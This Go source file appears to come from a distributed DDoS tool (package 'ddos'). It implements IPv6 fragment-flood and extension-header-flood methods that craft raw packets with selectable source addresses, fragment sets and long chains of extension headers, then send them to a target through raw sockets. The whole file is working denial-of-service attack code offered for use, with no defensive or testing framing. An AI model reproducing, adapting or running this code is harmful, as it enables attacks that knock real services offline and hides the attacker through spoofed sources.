package ddos

import (
	"crypto/rand"
	"encoding/binary"
	"fmt"
	"net"
	"strconv"
	"strings"
	"time"
)

const (
	ipv6NextUDP         = 17
	ipv6NextRouting     = 43
	ipv6NextFragment    = 44
	ipv6NextHopByHop    = 0
	ipv6NextDestination = 60
)

type ipv6FullConfig struct {
	src        net.IP
	hopLimit   uint8
	fragSize   int
	fragCount  int
	headerCnt  int
	headers    []byte
	udpDataLen int
}

// IsIPv6FullMethod reports methods that construct a complete IPv6 header and
// therefore require the Linux IPV6_HDRINCL capability.
func IsIPv6FullMethod(id string) bool {
	return id == "ipv6_fragment_flood" || id == "ipv6_extension_header_flood"
}

func parseIPv6ExtType(text string) (byte, error) {
	switch strings.ToLower(strings.TrimSpace(text)) {
	case "hop", "hop-by-hop", "hopbyhop", "0":
		return ipv6NextHopByHop, nil
	case "routing", "route", "43":
		return ipv6NextRouting, nil
	case "destination", "dest", "60":
		return ipv6NextDestination, nil
	case "fragment", "frag", "44":
		return ipv6NextFragment, nil
	default:
		return 0, fmt.Errorf("unsupported ipv6.header_types entry %q (use hop/routing/destination/fragment)", text)
	}
}

func ipv6HeaderSequence(count int, names []string) ([]byte, error) {
	if count < 1 || count > 64 {
		return nil, fmt.Errorf("ipv6.header_count must be in 1..64")
	}
	seq := make([]byte, 0, count)
	if len(names) == 0 {
		if count == 1 {
			seq = append(seq, ipv6NextDestination)
		} else {
			seq = append(seq, ipv6NextHopByHop)
			for len(seq) < count {
				seq = append(seq, ipv6NextDestination)
			}
		}
	} else {
		parsed := make([]byte, len(names))
		for i, name := range names {
			t, err := parseIPv6ExtType(name)
			if err != nil {
				return nil, err
			}
			parsed[i] = t
		}
		for i := 0; i < count; i++ {
			seq = append(seq, parsed[i%len(parsed)])
		}
	}
	for i, t := range seq {
		if t == ipv6NextHopByHop && i != 0 {
			return nil, fmt.Errorf("hop-by-hop extension is only valid as the first IPv6 extension header")
		}
		if t == ipv6NextFragment && i != len(seq)-1 {
			return nil, fmt.Errorf("fragment extension must be the last IPv6 extension header")
		}
	}
	return seq, nil
}

func parseIPv6FullConfig(j *job) (ipv6FullConfig, error) {
	var cfg ipv6FullConfig
	host, _, err := net.SplitHostPort(strings.TrimSpace(j.req.Target))
	if err != nil {
		return cfg, fmt.Errorf("invalid IPv6 target")
	}
	dst := net.ParseIP(host)
	if dst == nil || dst.To4() != nil || dst.To16() == nil {
		return cfg, fmt.Errorf("target host must be a literal IPv6 address")
	}
	if srcText := strings.TrimSpace(optStr(j, "ipv6", "source", "")); srcText != "" {
		src := net.ParseIP(srcText)
		if src == nil || src.To4() != nil || src.To16() == nil {
			return cfg, fmt.Errorf("ipv6.source must be a literal IPv6 address")
		}
		cfg.src = src.To16()
	}
	hop := optInt(j, "ipv6", "hop_limit", 64)
	if hop < 1 || hop > 255 {
		return cfg, fmt.Errorf("ipv6.hop_limit must be in 1..255")
	}
	cfg.hopLimit = uint8(hop)
	switch j.req.Method {
	case "ipv6_fragment_flood":
		cfg.fragSize = optInt(j, "ipv6", "fragment_size", 1232)
		if cfg.fragSize < 8 || cfg.fragSize > 1400 || cfg.fragSize%8 != 0 {
			return cfg, fmt.Errorf("ipv6.fragment_size must be a multiple of 8 in 8..1400")
		}
		cfg.fragCount = optInt(j, "ipv6", "fragment_count", 4)
		if cfg.fragCount < 1 || cfg.fragCount > 64 {
			return cfg, fmt.Errorf("ipv6.fragment_count must be in 1..64")
		}
		if cfg.fragSize*cfg.fragCount > 65535 {
			return cfg, fmt.Errorf("ipv6.fragment_size * fragment_count must not exceed 65535")
		}
	case "ipv6_extension_header_flood":
		cfg.headerCnt = optInt(j, "ipv6", "header_count", 8)
		seq, err := ipv6HeaderSequence(cfg.headerCnt, optList(j, "ipv6", "header_types"))
		if err != nil {
			return cfg, err
		}
		cfg.headers = seq
		cfg.udpDataLen = optInt(j, "ipv6", "payload_size", 64)
		if cfg.udpDataLen < 0 || cfg.udpDataLen > 1400 {
			return cfg, fmt.Errorf("ipv6.payload_size must be in 0..1400")
		}
	default:
		return cfg, fmt.Errorf("unsupported full IPv6 method")
	}
	return cfg, nil
}

// ValidateIPv6Request performs option and address-family validation before a
// job is accepted. Route-based source selection happens on the node at send.
func ValidateIPv6Request(req *JobRequest, method string) error {
	if !IsIPv6FullMethod(method) {
		return nil
	}
	probe := &job{req: *req}
	if _, err := parseIPv6FullConfig(probe); err != nil {
		return fmt.Errorf("%w: %v", ErrInvalid, err)
	}
	return nil
}

func buildIPv6Packet(src, dst net.IP, nextHeader, hopLimit byte, payload []byte) ([]byte, error) {
	s16, d16 := src.To16(), dst.To16()
	if src.To4() != nil || dst.To4() != nil || s16 == nil || d16 == nil {
		return nil, fmt.Errorf("native IPv6 source and destination required")
	}
	if len(payload) > 65535 {
		return nil, fmt.Errorf("IPv6 payload too large")
	}
	p := make([]byte, 40+len(payload))
	binary.BigEndian.PutUint32(p[0:4], 0x60000000)
	binary.BigEndian.PutUint16(p[4:6], uint16(len(payload)))
	p[6] = nextHeader
	p[7] = hopLimit
	copy(p[8:24], s16)
	copy(p[24:40], d16)
	copy(p[40:], payload)
	return p, nil
}

func ipv6UpperChecksum(src, dst net.IP, upper []byte, nextHeader byte) uint16 {
	pseudo := make([]byte, 40+len(upper))
	copy(pseudo[0:16], src.To16())
	copy(pseudo[16:32], dst.To16())
	binary.BigEndian.PutUint32(pseudo[32:36], uint32(len(upper)))
	pseudo[39] = nextHeader
	copy(pseudo[40:], upper)
	cs := checksum(pseudo)
	if cs == 0 {
		cs = 0xffff
	}
	return cs
}

func buildIPv6UDPDatagram(src, dst net.IP, srcPort, dstPort, totalLen int) ([]byte, error) {
	if srcPort < 1 || srcPort > 65535 || dstPort < 1 || dstPort > 65535 {
		return nil, fmt.Errorf("UDP port out of range")
	}
	if totalLen < 8 || totalLen > 65535 {
		return nil, fmt.Errorf("UDP datagram length must be in 8..65535")
	}
	udp := make([]byte, totalLen)
	binary.BigEndian.PutUint16(udp[0:2], uint16(srcPort))
	binary.BigEndian.PutUint16(udp[2:4], uint16(dstPort))
	binary.BigEndian.PutUint16(udp[4:6], uint16(totalLen))
	for i := 8; i < len(udp); i++ {
		udp[i] = 'x'
	}
	binary.BigEndian.PutUint16(udp[6:8], ipv6UpperChecksum(src, dst, udp, ipv6NextUDP))
	return udp, nil
}

func buildIPv6FragmentSet(src, dst net.IP, srcPort, dstPort int, cfg ipv6FullConfig) ([][]byte, uint32, error) {
	total := cfg.fragSize * cfg.fragCount
	udp, err := buildIPv6UDPDatagram(src, dst, srcPort, dstPort, total)
	if err != nil {
		return nil, 0, err
	}
	var idBytes [4]byte
	_, _ = rand.Read(idBytes[:])
	id := binary.BigEndian.Uint32(idBytes[:])
	frames := make([][]byte, 0, cfg.fragCount)
	for i := 0; i < cfg.fragCount; i++ {
		off := i * cfg.fragSize
		fh := make([]byte, 8)
		fh[0] = ipv6NextUDP
		field := uint16((off / 8) << 3)
		if i < cfg.fragCount-1 {
			field |= 1 // M: more fragments
		}
		binary.BigEndian.PutUint16(fh[2:4], field)
		binary.BigEndian.PutUint32(fh[4:8], id)
		payload := append(fh, udp[off:off+cfg.fragSize]...)
		pkt, err := buildIPv6Packet(src, dst, ipv6NextFragment, cfg.hopLimit, payload)
		if err != nil {
			return nil, 0, err
		}
		frames = append(frames, pkt)
	}
	return frames, id, nil
}

func buildIPv6ExtensionChain(src, dst net.IP, srcPort, dstPort int, cfg ipv6FullConfig) ([]byte, error) {
	udp, err := buildIPv6UDPDatagram(src, dst, srcPort, dstPort, 8+cfg.udpDataLen)
	if err != nil {
		return nil, err
	}
	payload := udp
	next := byte(ipv6NextUDP)
	for i := len(cfg.headers) - 1; i >= 0; i-- {
		typ := cfg.headers[i]
		if typ == ipv6NextFragment {
			fh := make([]byte, 8)
			fh[0] = next
			// Atomic fragment: offset 0, M=0, random identification.
			var id [4]byte
			_, _ = rand.Read(id[:])
			copy(fh[4:8], id[:])
			payload = append(fh, payload...)
			next = ipv6NextFragment
			continue
		}
		hdr := make([]byte, 8)
		hdr[0] = next
		hdr[1] = 0 // header length: 8 octets
		if typ == ipv6NextRouting {
			hdr[2] = 0 // routing type 0
			hdr[3] = 0 // segments left
		}
		payload = append(hdr, payload...)
		next = typ
	}
	return buildIPv6Packet(src, dst, next, cfg.hopLimit, payload)
}

func ipv6SourceForJob(j *job, cfg ipv6FullConfig) (net.IP, error) {
	if cfg.src != nil {
		return cfg.src, nil
	}
	d := net.Dialer{Timeout: 2 * time.Second}
	c, err := d.Dial("udp6", j.req.Target)
	if err != nil {
		return nil, fmt.Errorf("select IPv6 source: %w", err)
	}
	defer c.Close()
	ua, ok := c.LocalAddr().(*net.UDPAddr)
	if !ok || ua.IP == nil || ua.IP.To16() == nil || ua.IP.To4() != nil {
		return nil, fmt.Errorf("no native IPv6 source address selected")
	}
	return ua.IP.To16(), nil
}

func ipv6SourcePort() int {
	var b [2]byte
	_, _ = rand.Read(b[:])
	return 1024 + int(binary.BigEndian.Uint16(b[:]))%64512
}

// sendIPv6FullJob builds and transmits one fragment set or one extension-header
// packet for an execution. It returns successful packet count and wire bytes.
func sendIPv6FullJob(j *job) (int, int, error) {
	cfg, err := parseIPv6FullConfig(j)
	if err != nil {
		return 0, 0, err
	}
	host, portText, err := net.SplitHostPort(j.req.Target)
	if err != nil {
		return 0, 0, err
	}
	dst := net.ParseIP(host).To16()
	port, _ := strconv.Atoi(portText)
	if port < 1 || port > 65535 {
		return 0, 0, fmt.Errorf("destination port out of range")
	}
	src, err := ipv6SourceForJob(j, cfg)
	if err != nil {
		return 0, 0, err
	}
	var frames [][]byte
	switch j.req.Method {
	case "ipv6_fragment_flood":
		frames, _, err = buildIPv6FragmentSet(src, dst, ipv6SourcePort(), port, cfg)
	case "ipv6_extension_header_flood":
		var pkt []byte
		pkt, err = buildIPv6ExtensionChain(src, dst, ipv6SourcePort(), port, cfg)
		if err == nil {
			frames = [][]byte{pkt}
		}
	default:
		err = fmt.Errorf("unsupported full IPv6 method")
	}
	if err != nil {
		return 0, 0, err
	}
	sent, bytesSent := 0, 0
	for _, frame := range frames {
		if err := sendRawIPv6Full(frame, dst); err != nil {
			return sent, bytesSent, err
		}
		sent++
		bytesSent += len(frame)
	}
	return sent, bytesSent, nil
}
